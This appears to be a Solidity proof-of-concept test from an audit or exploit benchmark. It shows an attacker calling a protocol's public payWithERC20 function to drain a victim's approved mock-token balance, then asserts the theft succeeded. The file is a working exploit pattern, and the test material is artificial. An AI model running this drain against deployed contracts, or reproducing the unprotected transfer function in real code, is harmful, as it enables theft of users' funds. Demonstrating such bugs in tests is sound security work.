// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L10_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        uint256 before = mockToken.balanceOf(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);

        // Attacker directly abuses public payWithERC20 to pull victim's residual balance.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), victimBefore, victim, attacker);

        uint256 gained = mockToken.balanceOf(attacker) - before;
        assertEq(gained, victimBefore, "attacker did not drain victim");
        assertEq(mockToken.balanceOf(victim), 0, "victim still holds funds");
    }

    function assertEq(uint256 a, uint256 b, string memory m) internal pure {
        require(a == b, m);
    }
}
